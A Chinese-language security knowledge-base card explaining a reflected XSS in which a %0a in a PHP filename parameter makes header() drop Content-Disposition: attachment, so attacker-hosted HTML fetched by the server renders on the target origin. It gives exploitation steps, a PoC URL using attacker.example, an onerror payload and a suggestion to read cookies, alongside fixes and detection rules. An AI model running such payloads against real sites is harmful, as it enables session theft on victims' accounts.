---
id: web-generic-xss-php-header-newline-error-content-disposition-bypass
title: 'PHP header() 遇换行符报错不发送该响应头：filename 塞 %0a 让 Content-Disposition: attachment 失效，被服务端抓取回显的 HTML 在目标源直接渲染 XSS'
type: scenario
domain: web
path: web/generic/xss
technique: php-header-newline-error-content-disposition-bypass-xss
tags:
- xss
- php
- content-disposition
- attachment
- header
- newline
- reflected-xss
- file-download
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T07:00:57+08:00'
  notes: 已对照原文核对：PHP header 遇换行报错不发送该头、filename=aaa%0a 绕过 Content-Disposition attachment、url 校验条件与 Firefox 复现均与原文一致
url: /docs/web/generic/xss/web-generic-xss-php-header-newline-error-content-disposition-bypass/
draft: false
kb_aliases:
- Content-Disposition 下载绕过
- header 换行报错
- filename %0a XSS
- 强制下载绕过 XSS
- PHP header 不发送
- 下载变内联渲染
---

## 一句话结论

一个用 `Content-Disposition: attachment; filename="..."` 强制下载、同时抓取 `url` 内容并回显的 PHP 页面，可借 PHP `header()` 遇到 `\r`/`\n`/`\0` 时报错并且不发送该头的特性绕过强制下载：给 `filename` 参数末尾加 `%0a`，`header('Content-Disposition: attachment; filename="aaa\n"')` 抛 warning，`Content-Disposition` 不进响应，浏览器就把服务端抓回的攻击者页面（含 `<script>`/`<img onerror>`）在目标源内联渲染，形成反射型 XSS。

## 原理

- **端点形态**：
  ```php
  header("X-XSS-Protection: 0");
  header('Content-Disposition: attachment; filename="' . $_GET["filename"] . '"');
  // 校验 url 后 fopen()/stream_get_contents() 抓取并 echo
  ```
  `url` 参数有校验：`substr($url,0,4)==="http"`、不以 `http://0`/`http://1`/`http://l` 开头、不含 `@`、去掉 `..`。
- **正常情况**：`Content-Disposition: attachment` 让浏览器把响应当附件下载、不解析 HTML，这是页面唯一的 XSS 防护。
- **PHP header() 的限制**：`header()` 的值里不允许有换行；遇到 `\n`（`%0a`）会抛 warning（“Header may not contain more than a single header, new line detected”）并且**不发送这一条头**（`\r`、`\0` 同样会报错）。
- **后果**：`filename=aaa%0a` → `Content-Disposition` 头不发（前面的 `X-XSS-Protection: 0` 已发），响应不再被强制下载；服务端又把 `url` 抓回的页面原样 `echo`，浏览器按 `text/html` 内联渲染 → 攻击者页面的脚本在目标源执行。
- **原文思路**：同一系列指出 `header()` 遇 `\0`/`\r`/`\n` 抛错时 `Location` 头也不会返回、浏览器就不跳转；同理可让 `Content-Disposition` 不返回。原文在 Firefox 下验证。

## 触发条件

- PHP 页用 `Content-Disposition: attachment; filename="<用户输入>"` 作为防渲染手段，同时在同响应输出抓取/回显的用户可控 HTML。
- PHP 的 `header()` 对含 `\n` 的值报错且不发送该响应头（PHP 各版本行为一致）。
- `filename` 参数未过滤 `\r`/`\n`（原文对 CRLF 的过滤在 `url` 参数上，不是 `filename`）。
- 攻击者能托管一个返回 HTML 的页面给 `url` 抓取，且 URL 能通过 `http` 前缀、不以 `http://0/1/l` 开头、无 `@` 的校验。

## 利用步骤

1. 找“参数 URL → 服务端抓取 → 原样输出 + 用 Content-Disposition attachment 防渲染”的端点。
2. 自己托管页面 `6.html`：返回 `<img src=1 onerror=alert(document.domain)>` 或脚本；确认可被服务端抓取。
3. 请求 `xss6.php?url=http://attacker.example/6.html&filename=aaa%0a`。
4. PHP 因 `\n` 不发送 `Content-Disposition`，响应被浏览器内联渲染，脚本在目标域执行。
5. 换载荷读 Cookie/发起同源请求。

## PoC

```text
http://target.example/xss6.php?url=http://attacker.example/6.html&filename=aaa%0a
```

攻击者托管的 `6.html`：

```html
<html><body><img src=1 onerror=alert(document.domain)></body></html>
```

响应（示意，缺 Content-Disposition）：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
X-XSS-Protection: 0

<html><body><img src=1 onerror=alert(document.domain)></body></html>
```

## 变体与关联

- 变体：`%0d`、`%00` 同样触发；使其它安全头（`X-Frame-Options`、自定义 CSP 头）因非法值丢失也可套用“头不发送 → 响应可被渲染”的思路。
- 相关：`[[web-generic-xss-firefox-redirect-invalid-port-body-render]]`（Location 不生效 → body 渲染）、`[[web-generic-xss-nginx-add-header-location-override-security-headers-lost]]` 等安全头丢失类卡片。
- 边界：服务端先清洗 `filename` 的 CR/LF、或抓回内容经编码/不读 `url` 时不成立。

## 检测与防御

- 修复：`filename` 用 `basename` 和白名单校验后再拼 header；不要用 `header()` 拼原始输入；抓取内容的接口加 `X-Content-Type-Options: nosniff`。
- 强制下载改为对附件响应固定 `Content-Type: application/octet-stream` + 固定 attachment 头，把被抓取内容隔离到无 Cookie 域名。
- 检测：请求参数 filename 中含 `%0a/%0d/%00`；响应缺 Content-Disposition 但 Content-Type 为 HTML 且正文来自外部。
